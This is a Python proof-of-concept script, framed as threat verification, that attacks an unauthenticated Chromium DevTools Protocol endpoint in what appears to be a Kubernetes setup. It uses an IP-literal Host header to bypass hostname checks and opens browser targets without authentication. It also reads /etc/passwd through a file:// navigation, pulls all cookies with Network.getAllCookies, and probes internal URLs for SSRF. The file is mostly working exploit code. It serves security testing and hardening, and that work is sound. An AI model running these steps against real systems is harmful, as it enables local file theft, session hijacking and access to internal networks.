#!/usr/bin/env python3
"""
Executable CDP (Chrome DevTools Protocol) threat & sandbox verification script.
Uses Python 3 stdlib only.

Verifies against a running Chromium CDP endpoint (default 127.0.0.1:9222):
  1. Host header enforcement: Host: kubeclaw-chromium:9222 is rejected (HTTP 500),
     but Host: 127.0.0.1:9222 or Host: <container-ip>:9222 is accepted (DNS-rebinding/
     IP-literal bypass of Kubernetes Service-name Host checks).
  2. Unauthenticated CDP access: /json/version and /json/new succeed with zero auth.
  3. Local filesystem read via Page.navigate("file:///etc/passwd") + Runtime.evaluate.
  4. SSRF probe via Page.navigate / fetch() to an internal target (optional --ssrf-url).
  5. Cookie / storage extraction via Network.getAllCookies & Runtime.evaluate.
"""

import argparse
import base64
import hashlib
import http.client
import json
import os
import socket
import struct
import sys
import time
import urllib.parse


def http_request(host, port, method, path, headers=None):
    conn = http.client.HTTPConnection(host, port, timeout=5)
    conn.request(method, path, headers=headers or {})
    resp = conn.getresponse()
    body = resp.read().decode("utf-8", errors="replace")
    conn.close()
    return resp.status, body


class MinimalWS:
    """Minimal RFC 6455 WebSocket client using Python stdlib sockets."""

    def __init__(self, ws_url, host_override=None):
        parsed = urllib.parse.urlparse(ws_url)
        host = parsed.hostname
        port = parsed.port or 80
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query

        self.sock = socket.create_connection((host, port), timeout=10)
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        req_host = host_override or f"{host}:{port}"
        req = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {req_host}\r\n"
            f"Upgrade: websocket\r\n"
            f"Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            f"Sec-WebSocket-Version: 13\r\n\r\n"
        )
        self.sock.sendall(req.encode("ascii"))
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise RuntimeError("WebSocket handshake closed prematurely")
            buf += chunk
        header_end = buf.index(b"\r\n\r\n") + 4
        status_line = buf[:header_end].split(b"\r\n", 1)[0].decode("ascii", "replace")
        if "101 " not in status_line:
            raise RuntimeError(f"WebSocket handshake failed: {status_line}")
        self.extra = buf[header_end:]
        self._msg_id = 0

    def _recv_exact(self, n):
        while len(self.extra) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise EOFError("WebSocket closed")
            self.extra += chunk
        out = self.extra[:n]
        self.extra = self.extra[n:]
        return out

    def send_text(self, text):
        payload = text.encode("utf-8")
        frame = bytearray([0x81])
        length = len(payload)
        if length < 126:
            frame.append(0x80 | length)
        elif length < 65536:
            frame.append(0x80 | 126)
            frame.extend(struct.pack("!H", length))
        else:
            frame.append(0x80 | 127)
            frame.extend(struct.pack("!Q", length))
        mask = os.urandom(4)
        frame.extend(mask)
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        frame.extend(masked)
        self.sock.sendall(bytes(frame))

    def recv_text(self):
        while True:
            b1, b2 = self._recv_exact(2)
            opcode = b1 & 0x0F
            masked = (b2 & 0x80) != 0
            length = b2 & 0x7F
            if length == 126:
                (length,) = struct.unpack("!H", self._recv_exact(2))
            elif length == 127:
                (length,) = struct.unpack("!Q", self._recv_exact(8))
            mask = self._recv_exact(4) if masked else b""
            data = self._recv_exact(length)
            if masked:
                data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
            if opcode == 0x8:
                raise EOFError("WebSocket close frame")
            if opcode == 0x9:
                # Ping -> ignore or Pong
                continue
            if opcode == 0x1:
                return data.decode("utf-8", errors="replace")

    def cdp_call(self, method, params=None):
        self._msg_id += 1
        cid = self._msg_id
        self.send_text(json.dumps({"id": cid, "method": method, "params": params or {}}))
        while True:
            msg = json.loads(self.recv_text())
            if msg.get("id") == cid:
                if "error" in msg:
                    raise RuntimeError(f"CDP error for {method}: {msg['error']}")
                return msg.get("result", {})

    def close(self):
        self.sock.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9222)
    ap.add_argument("--pod-ip", default="")
    ap.add_argument("--ssrf-url", default="")
    args = ap.parse_args()

    # 1. Host header check
    st_svc, body_svc = http_request(
        args.host, args.port, "GET", "/json/version",
        headers={"Host": f"kubeclaw-chromium:{args.port}"}
    )
    print(f"[Host check: service-name] HTTP {st_svc}: {body_svc.strip()[:120]}")

    st_lo, body_lo = http_request(
        args.host, args.port, "GET", "/json/version",
        headers={"Host": f"127.0.0.1:{args.port}"}
    )
    ver = json.loads(body_lo)
    print(f"[Host check: 127.0.0.1] HTTP {st_lo}: Browser={ver.get('Browser')}")

    if args.pod_ip:
        st_ip, _ = http_request(
            args.host, args.port, "GET", "/json/version",
            headers={"Host": f"{args.pod_ip}:{args.port}"}
        )
        print(f"[Host check: IP literal {args.pod_ip}] HTTP {st_ip} (bypassed hostname restriction)")

    # 2. Unauthenticated target creation
    st_new, body_new = http_request(
        args.host, args.port, "PUT", "/json/new?about:blank",
        headers={"Host": f"127.0.0.1:{args.port}"}
    )
    target = json.loads(body_new)
    ws_url = target["webSocketDebuggerUrl"].replace(f"127.0.0.1:{args.port}", f"{args.host}:{args.port}")
    print(f"[Target created unauthenticated] HTTP {st_new}: id={target['id']}")

    ws = MinimalWS(ws_url, host_override=f"127.0.0.1:{args.port}")
    try:
        ws.cdp_call("Page.enable")
        ws.cdp_call("Runtime.enable")
        ws.cdp_call("Network.enable")

        # 3. Arbitrary file:// read
        ws.cdp_call("Page.navigate", {"url": "file:///etc/passwd"})
        time.sleep(0.5)
        res = ws.cdp_call(
            "Runtime.evaluate",
            {"expression": "document.body ? document.body.innerText.split('\\n').slice(0, 3).join(' | ') : ''", "returnByValue": True},
        )
        passwd_sample = res.get("result", {}).get("value", "")
        print(f"[Threat: file:///etc/passwd via Page.navigate] {passwd_sample}")

        # 4. Runtime.evaluate + Cookie extraction
        ws.cdp_call("Page.navigate", {"url": "data:text/html,<h1>cdp-test</h1>"})
        time.sleep(0.2)
        ws.cdp_call("Network.setCookie", {
            "name": "session_token",
            "value": "secret-session-12345",
            "domain": "example.internal",
            "path": "/",
        })
        cookies = ws.cdp_call("Network.getAllCookies")
        print(f"[Threat: Network.getAllCookies] count={len(cookies.get('cookies', []))} sample={cookies.get('cookies', [])[:1]}")

        # 5. Optional SSRF probe
        if args.ssrf_url:
            ws.cdp_call("Page.navigate", {"url": args.ssrf_url})
            time.sleep(0.5)
            ssrf_res = ws.cdp_call(
                "Runtime.evaluate",
                {"expression": "document.body ? document.body.innerText.slice(0, 200) : ''", "returnByValue": True},
            )
            print(f"[Threat: SSRF {args.ssrf_url}] {ssrf_res.get('result', {}).get('value', '')!r}")
    finally:
        ws.close()
        http_request(
            args.host, args.port, "GET", f"/json/close/{target['id']}",
            headers={"Host": f"127.0.0.1:{args.port}"}
        )


if __name__ == "__main__":
    main()
